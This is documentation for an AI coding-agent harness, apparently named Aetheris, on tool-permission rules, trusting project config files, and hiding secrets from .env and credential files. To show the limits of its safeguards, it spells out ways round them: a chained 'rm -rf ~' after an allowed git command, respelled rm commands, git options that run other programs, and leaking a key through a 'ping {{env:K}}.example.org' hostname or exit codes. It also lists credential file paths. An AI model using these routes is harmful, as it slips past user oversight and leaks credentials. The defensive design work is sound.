# Tool Permissions and Secrets

[← README](../README.md)

## Tool Permissions

Until now the only gate was the approval prompt, and `/automode on` turned it
off for everything at once - including `run_cmd` and `delete_file`. Rules give
the middle ground.

**Modes.** Shift+Tab at the prompt moves through five of them, and the one in
force is shown under the prompt: `manual` (everything guarded asks), `plan`
(a plan is approved first), `accept-edits` (file writes, edits, copies and moves
inside the project go through; `run_cmd`, `delete_file` and any path outside the
project still ask), `deepthink`, and `auto` (nothing asks). `/mode` lists them.
No file tool writes anything under a `.git`, in any mode - git runs what its
config and hooks name (*No rule reaches the harness's own controls*, below).
A deny rule refuses a call in every mode, `auto` included.

**Typing while it works.** Nothing stops you: the box stays at the bottom, and what is in it is still there at the next prompt, so an answer can be written while the model is still finishing. The one thing it will not do is *answer* something - a question that appears mid-turn takes the box off the screen, keeps what was in it for later and throws away any key still on its way, because approving a `delete_file` with a half-typed sentence is not a thing that should be possible.

Rules are read from `./.permissions.json` and `~/.aetheris/permissions.json`;
rules from both files apply. Copy `.permissions.json.example` to start.

**A project file is trusted before it is used.** `./.mcp.json` and
`./.permissions.json` come with the repository, and a repository you just
cloned is somebody else's instructions: its `.mcp.json` starts commands with
your environment variables filled in, and its `.permissions.json` can allow
`run_cmd` outright. So at startup (and on `/mcp reload` or `/perms reload`)
each one is shown - the commands it would start, the calls it would allow - and
you are asked whether to trust it. At a terminal every undecided file and
plugin is one checklist: ↑↓ (and Tab) move, Space checks a row, `a` checks them
all, `v` shows the row's commands in full where the lines above had to cut them
short, and Enter on **Approve** trusts the checked rows and not the others - with
nothing checked it asks for a second Enter, since that refuses every plugin
for good (Esc decides nothing, and you are asked again next time). Over a pipe or from a phone each
one is asked as `Trust this file? [y/n]`.

| Answer | What happens |
|:---|:---|
| **y** | Used. Remembered in `~/.aetheris/trusted-configs.json` (or `~/.localchat/`) against the file's sha256, so a `git pull` that changes it is asked about again |
| **n** | Not used this session - no MCP server from it starts, and of its permission rules only the `deny` ones apply. Not saved: you are asked again next time |
| `-p` | Nothing can be asked, so an untrusted file is not used; run `aetheris` there once interactively to trust it |

The files in `~/.aetheris/` are yours and are always used.

```json
{
  "allow": ["run_cmd(git status)", "mcp__filesystem__*"],
  "deny":  ["delete_file", "run_cmd(rm *)", "write_file(*/.env)"]
}
```

A rule is a tool name, optionally followed by a pattern in parentheses matched
against the call's main argument - the command for `run_cmd`, the path for a
file tool, the URL for a network tool. Both halves accept `*` and `?`. A pattern
with no wildcard also covers `<pattern> <anything>`, so `run_cmd(git status)`
already allows `git status --short`. A pattern that starts with `=` is exactly
what follows it, wildcards and all: `run_cmd(=rm *.tmp)` allows that command and
no other, which is what `a` at a question saves.

Claude Code's rules work as well, read the way Claude Code reads them:

| Claude Code rule | Covers here |
| :--- | :--- |
| `Bash(rm *)`, `Bash(rm:*)` | `run_cmd` (`rm:*` is `rm`, with or without arguments - not `rmdir`) |
| `Edit(...)`, `Write(...)`, `MultiEdit(...)`, `NotebookEdit(...)` | every tool that writes a file: `write_file`, `edit_file`, `multi_edit`, `edit_notebook`, `delete_file`, `copy_file`, `move_file`. As an **allow**, not `delete_file` or `move_file` - Claude Code has no tool that deletes |
| `Read(...)` | `read_file`, `read_notebook`, `view_image`, `get_code_skeleton`, `query_ast_node`, `list_dir`. As a **deny**, `search_in_file`, `find_symbol` and `git_diff` leave those files out as well |
| `WebFetch(domain:example.com)` | `get_url` to that host (`*.example.com` for its subdomains) |
| `Agent`, `Task`, `TaskStop`, ... | the matching tool, by current or old name |

In those path rules `//p` is absolute, `~/p` is in your home, `/p` starts
where the rule's file is - the project for `.permissions.json`, `~/.aetheris/`
for the user file - and `p` or `./p` is relative - so `Edit(/src/**)` in a
project's file is that project's `src`, not `/src`, wherever the harness has
moved to since. A native rule (`write_file(/etc/*)`) keeps its plain meaning.

A path is matched as the file it names, not as the text the model typed:
relative to the working directory when it is inside it, absolute either way,
with `..` resolved and a symlink followed. So `write_file(*/.env)` denies
`.env`, `./.env` and `docs/../.env` alike, and `edit_file(src/*)` does not
allow `src/../../etc/passwd`. A call that names two paths - `copy_file`,
`move_file` - is allowed only when both are.

A **deny** on a tool that writes a file's content (`write_file`, `edit_file`,
`multi_edit`, `edit_notebook`, `copy_file`) holds for every tool that writes
it: `deny write_file(*/.env)` also stops `copy_file`, `move_file` and
`edit_notebook` from putting anything at `.env`, and from copying it away. It
does not stop `delete_file` - denying an edit is not denying a removal; add
`delete_file(*/.env)` for that. An allow stays on the tool it names. On Windows and macOS a path is compared
without regard to case, as their file systems do by default.

**Reading outside the project asks.** `read_file`, `list_dir`, `view_image` and
the code-structure tools read anything in the working directory without a
question; a path outside it (`~/.ssh`, another project) gets an approval prompt
first. `a` there, or a rule such as `read_file(/home/me/notes/*)`, allows it.

- **deny** does not run and does not ask. The tool's handler is never reached,
  and the model is told it is blocked so it stops retrying.
- **allow** runs without a prompt.
- Everything else asks, exactly as before - an empty rule set changes nothing.

### What a rule does not cover

A rule is matched against the call's argument **as text**, and it is worth being
plain about what that does and does not buy you.

**An allow rule stops at the command it names.** `run_cmd` runs its command
through a shell, so `git status && rm -rf ~` starts with the text
`run_cmd(git status)` allows. It is not allowed: an operator the rule itself
does not contain - `;` `&&` `||` `|` `` ` `` `$(` `${` `>` `<` - means the
command does more than the rule accounts for, and it falls through to the
approval prompt instead. A rule that asks for a pipeline outright, such as
`run_cmd(git log * | grep *)`, still gets one.

**`run_cmd(git *)` does not cover git running another program.** git can be
told to start one from its own command line: `-c core.pager=...`, `--exec-path`,
`--upload-pack`, `rebase --exec`, `config alias.x '!...'`, `submodule foreach`,
`bisect run`, `difftool --extcmd`, `log --output=<file>`. Under a wildcard rule
each of these goes to the approval prompt, unless the rule names it, as in
`run_cmd(git config user.*)`. **Other programs are not checked the same way.**
`run_cmd(npm *)`, `run_cmd(python *)` and `run_cmd(make *)` each run whatever
the project or the arguments say, so allowing one of them with `*` allows nearly
anything.

**A deny rule is a stop sign, not a sandbox.** It matches text, and text can be
rewritten: `run_cmd(rm *)` denies `rm -rf x` and does not recognise
`sh -c 'rm -rf x'` or `/bin/rm -rf x`. Those fall through to the approval
prompt, so the prompt is still between the model and the command - but with
`/automode on` there is no prompt, and then a deny rule is only as good as the
spelling the model happened to use. Deny is for the mistakes you expect, not for
an adversary.

**No rule reaches the harness's own controls.** The files in `~/.aetheris/` that
decide what may run - `settings.json`, `sidebar.json`, `permissions.json`, `hooks.json`,
`mcp.json` and the `.last-good` copy of each, `trusted-configs.json` (and `providers.json`, which holds the keys) -
are refused to every file tool, and so are the ones that run commands here without
a question: `~/.claude/settings.json`, everything in a trusted plugin's folder,
the two lists that say which folders are plugins (`~/.aetheris/plugins.json` and
`~/.claude/plugins/installed_plugins.json`), `~/.aetheris/sandbox-git.json`, and
anything inside a repository's `.git` - its config and hooks are run by
auto-commit. They are refused through a symlink too, whatever the rules say
and even under `/automode`. Otherwise an allow on `write_file(*)` would be an
allow on `AUTO_ALLOW`. `/set`, `/perms` and `/hooks` change them; so can you, by
hand. A `run_cmd` that writes one is not recognised, since a command's effects
cannot be read off its text, but it still goes through the approval prompt.

**A pattern is never empty.** `write_file()` reads as "calls with no arguments"
and would have meant the opposite, so it is refused at load time and named in
`/perms`. Write the bare tool name, `write_file`, when you mean every call.

**`run_python` takes no pattern at all.** A rule matches one argument as text,
and the argument here is a program - `run_python(import *)` would mean nothing
useful and would read as though it meant something. So the only rule is the
bare `run_python`, which allows every snippet, and the prompt shows the code
before it runs. Allowing it is worth roughly what allowing `run_cmd` outright
is worth; the difference is that the prompt is showing you exactly what will
run.

At an approval prompt the choices are now `[y/n/a]`, where `a` allows this
exact call from now on and appends the rule to `.permissions.json`. `/perms`
lists the active rules, `/perms allow <rule>` and `/perms deny <rule>` add one
by hand, and `/perms reload` re-reads the files.

**A long call is cut to fit, and says so.** When a command, the text fed to it
or a Python snippet would fill the screen, the box shows its first and last
lines with `… 33 more lines · Ctrl+O or click` between them. **Ctrl+O**, or a
click on the box, opens it in place; the same again folds it. The end always
stays in view, and with no keyboard to open it by - a pipe, the remote - the
whole of it is shown.

A file write or edit shows its change as a diff above the prompt - and with
`/automode` on, where there is no prompt, the diff is still shown. It reads
"Updating app.py with 2 additions and 1 removal", then each changed line with
its number: removed rows on red, added rows on green, and the words that
changed inside an edited line marked more strongly. The box under it no longer
repeats the text as `from:` / `to:`; a remote approver gets the same diff as
text, and the call above it counts a file tool's text (`content: 12 lines`)
instead of printing it. When the
diff has more than one hunk, `h` is offered as well: each hunk is then asked
about in turn, only the kept ones are written, and the model is told which
were dropped so it does not quietly put them back.

### Secrets in `.env`

A `.env` is the one file in a project whose *contents* are the secret, and a
value the model reads does not stay read: it goes to the provider, so a hosted
model means the key is now their problem too, and it is written into
`~/.aetheris/sessions/*.json` and stays there. One `read_file` puts a key in
two places nobody would think to check.

So the harness reads the file and the model does not. What it is handed is

```
STRIPE_KEY={{env:STRIPE_KEY}}
DATABASE_URL="{{env:DATABASE_URL}}"
APP_ENV=development
```

and when it writes that placeholder back - in a `run_cmd`, a `call_api`
header, a `run_python` snippet - the harness puts the real value in on the way
to the tool. Never in a `get_url`: that tool runs without asking, so a URL
carrying a key would leave the machine with nobody having approved it; it
refuses a placeholder and points the model at `call_api`, which asks. `curl -H "Authorization: Bearer {{env:STRIPE_KEY}}"`
works, and the model has still never seen the key. The approval prompt shows
the placeholder too, with a line saying which secret is filled in, so approving
is not a way to find out either.

**What counts as a secret**, exactly - because the rule is blunt on purpose
and it shows:

1. the file is `.env`, `.env<anything>` (`.env.local`, `.env-prod`) or
   `<name>.env` (`db.env`), in any case (or a name in `SECRET_FILES`),
   anywhere under the working directory or the git tree - `apps/api/.env` in
   a monorepo included - except inside dependency and cache folders
   (`node_modules`, `.venv`, `.cache`, …); the same name in several files is
   several values, each hidden.
   A `.env` outside the project that a tool names (`read_file ../other/.env`)
   counts too. Anything with `example`, `sample`, `template`, `dist` or
   `default` in the name is skipped: those exist to be read;
2. the line parses as `KEY=value`, `export KEY=value` or `KEY: value`
   (a BOM and UTF-16 are read too), quotes stripped, `\"` unescaped and a
   `# comment` after the value left off. A quoted value that runs over several
   lines - a PEM key - is read to its closing quote (`"`, `'` or a backtick), and
   a setting's name found inside it is hidden but never filled in;
3. the **value** is at least `SECRET_MIN_LENGTH` (8) characters, is not a
   short number (a port, a timeout - a 12-digit account number is hidden),
   not a `${VARIABLE}` reference, not one of a short list of words that are
   never secrets (`true`, `localhost`, `production`, …), and - unless the
   name says it is a credential - not a localhost URL, an IP or a file path.

Then that value is replaced **wherever it appears**, in any text going to the
model or out over `/remote` - and so are the forms it is printed in: URL-encoded
(a connection string, a curl line), JSON-escaped, base64'd wherever it starts
in the encoded text (`| base64`, an HTTP Basic header), each line of a
multi-line value on its own, and the password inside a URL-shaped value
(`postgres://app:<password>@db`), decoded. Which is the whole point and also the surprise:
`PROJECT_DIR=aetheris` in your `.env` makes `aetheris` a secret, so
`!dir` comes back with `{{env:PROJECT_DIR}}` where the folder name was. Nothing
is wrong - a value that is also an ordinary word matches like an ordinary word,
and the alternative is a rule that sometimes lets a key through. When it
happens to a `!` command the harness now says so:

```
◆ PROJECT_DIR from .env is hidden in the copy the model gets. /set SECRET_REDACT off stops that.
```

The way out is to take the value out of `.env` rather than to loosen the rule:
it is not a secret, so it does not belong in the file the harness treats as
secret. `APP_ENV=development` and a port number are already left alone by (3).

What you type, and the instructions a conversation starts with, are gone over
too before they are sent, but there an ordinary word under an ordinary name
stays: with `SERVICE=payments` you can still ask to "rename the payments
module". A value whose name says it is a secret, or that does not look like a
word, is hidden there as well.

**A file is never how it gets out, or how it is lost.** A placeholder is
expanded into what *runs* and never into what is *saved*, so writing
`{{env:KEY}}` to a file and reading it back gives the model the placeholder
again - and writing that placeholder over the file that holds the real value is
refused outright - a `[hidden: ...]` label over a registry token the same -
because it would replace the key with its own name and
neither the model nor the person would see it happen. Writing
`.env.example` full of placeholders is fine, and is the case that rule exists
to keep working.

**Other credential files.** `credentials.json`, `.npmrc`, `.pypirc`,
`.netrc`, `.git-credentials`, gh's `hosts.yml`, `*.pem`, `*.key` and SSH
private keys (`id_*`) in the project, and `~/.aws/credentials`, `~/.npmrc`,
`~/.pypirc`, `~/.netrc`, `~/.git-credentials`, `~/.docker/config.json`,
`~/.config/gh/hosts.yml` and every private key in `~/.ssh` in your home
folder, have their secret values hidden as `[hidden: <file> <key>]` - every
entry (each `.netrc` machine, each AWS profile), the keys that hold one
(`client_secret`, `_authToken`, `password`, `aws_secret_access_key`, a token
given as the `.git-credentials` user, a private key's body - inside a JSON
string too), not a username or a key id. These are never filled back in:
npm, twine, ssh and aws read their own files.

#### A command that uses a secret

Hiding what a command prints cannot catch every form a secret can be printed
in - reversed, split up, hashed, or sent to a server. So whether a call that
has a secret filled in runs at all is decided on its own, **auto mode or
not**.

**`call_api`: granted by where it goes.** What you decide about a key is
where it may be sent, and a `call_api` URL says exactly that - its host is
read by the same code that sends the request, and a URL the parsers could
disagree about (a `\`, a control character) is not granted, nor is a request
with a `Host` header of its own or a placeholder before the path (its value
could be another host). The call is judged with its values filled in, as it is
sent, and a rule for `/safe/*` does not cover `/safe/../admin`. Grants are kept in
the project's permission file:

```json
{
  "allow": ["run_cmd(git *)"],
  "secrets": {
    "STRIPE_KEY": ["api.stripe.com"],
    "DB_PASSWORD": ["*.db.example.com"]
  }
}
```

A call is covered when its host is granted for every secret it fills in.
The question for one that is not shows the whole call - headers, body, stdin -
says where it goes and offers `y` (this
once), `s` (these secrets to this host for the rest of the session), `a` (the
same, kept) and `n`. `/secrets allow STRIPE_KEY api.stripe.com` grants one by
hand (a host without its port), `/secrets rules` lists them, `/secrets remove STRIPE_KEY [host]` takes
one back, and `/perms` shows them too. A grant is written to the permission
file already in use (`.permissions.json`, or `permissions.json` if that is
the one there) so its other rules stay in force.

**Commands (`run_cmd`, `run_python`) are never granted by host.** Where a
shell command sends something is decided by the shell, not by the URLs in
its text: a second host with no scheme, `ping {{env:K}}.example.org`, an
option the shell spells out of `$'..'` or `{a,b}`, a `| tr` that turns the key
back into text - each got a key past a reading of the command. They run under
a `SECRET_RULES` rule naming **exactly** that command (a wildcard in a command
rule covers nothing: it is room for `-x proxy` or a second host; so does any
rule when the call has a `stdin`, which it does not name), after a `y`
at the question (`a` keeps such an exact rule), or as `SECRET_USE` says.

| Setting | Default | What it does |
| :--- | :--- | :--- |
| `SECRET_RULES` | `[]` | Rules, in the permission-rule syntax: an exact command (`run_cmd(...)`, wildcards escaped as `[*]`), or a `call_api(https://api.stripe.com/*)` URL pattern - a `*` in its host matches within the host only. A rule that can cover nothing is marked in `/secrets rules` |
| `SECRET_USE` | `ask` | What happens to a call nothing covers: `ask` - you are asked, even in auto mode, and no answer within `SECRET_ASK_TIMEOUT` is a no; `blind` - it runs, and the model is told only its exit code (or HTTP status), never its output: it runs in the foreground to the end, its output is not saved to a file, and a command left waiting for input is stopped; `deny` - it is not run |
| `SECRET_ASK_TIMEOUT` | `120` | Seconds the question waits, at a terminal (for the whole question - a wrong answer does not start it again). Piped input is read as it comes |

A call that is not run is refused to the model ("it is listed for the
user"), and the turn goes on without it. A background sub-agent or a `-p`
run, with nobody to ask, refuses at once. `/secrets` lists them, as the
model wrote them (placeholders, never values); `/secrets run <n>` runs one
with the secret filled in and tells the model how it went; `/secrets forget
[n]` drops one or all. `/secrets` also lists which files are being hidden.

**A permission file the model rewrites stops being trusted.** A file you
trusted - or that the harness wrote for you, with `a` or `/secrets allow` - is
trusted for the contents it had then. Changed by a write tool afterwards, the
new contents gain nothing: the rules already read stay in force, and at the
next start or `/perms reload` you are asked about the file again. Until you say
yes there, only its `deny` rules apply.

**`blind` is against accidents, not against a model out to get the key.** It
keeps the output from the model, and nothing else: the command still runs
unasked, so it can write the key to a file that is read later, send it
anywhere, or give it away a byte at a time in its exit code. A blind
`run_python` ends with a new Python VM, so nothing it kept is left there. When
the model reads pages or repositories you do not trust, use `ask` or `deny`.

#### Never into a commit, and into an ignored .env only when you say

An **auto-commit** whose staged lines hold a real secret - a `.env` value, a
credential file's, a provider key, a credential from your environment, in any
of the forms above - is not made. The file is left on disk, unstaged, and the
harness names the secret it found. What you had staged yourself stays staged.

A placeholder written into a **git-ignored `.env*` file** (`.env.local` from
`.env.example`, say) asks - in auto mode too, with the same timeout - whether
to write the real values in. Yes fills them in; no, or no answer, writes the
placeholders. A file git keeps is never filled in, and nobody is asked.

**What this does not cover.** This is not complete protection, and nothing
here should be described to anyone as a guarantee. A secret that is not in
one of these files - typed into the chat, printed by a command that generates
it, pasted by you - is not known and is not hidden; a command a `SECRET_RULES`
rule or your `y` lets run can still send a secret anywhere it can reach; and a
value shorter than `SECRET_MIN_LENGTH` is left alone. **For anything that
matters, give the project a separate key with the least access it needs** -
a restricted Stripe key, a read-only database user, a token scoped to one
repository - so that a key that does get out can do little, and can be revoked
without touching anything else. `/set SECRET_REDACT off` turns all of this off.

### Credentials in your environment

`run_cmd` runs with your environment, minus the provider keys, so `gh`, `aws`
and the rest keep working. Their credentials stay **in the environment and out
of the conversation**: a variable whose name says it holds one (`*TOKEN*`,
`*SECRET*`, `*PASSWORD*`, `*API_KEY*`, `*ACCESS_KEY*`, `*AUTH*`, ...) has its
value replaced in every tool result by `[hidden: $NAME]`. `env` no longer hands
the model your `GH_TOKEN`, and a command that needs it writes `$GH_TOKEN` and
lets the shell fill it in. Names that only look like one, such as
`SSH_AUTH_SOCK` or a `*_SESSION_ID`, are left alone.
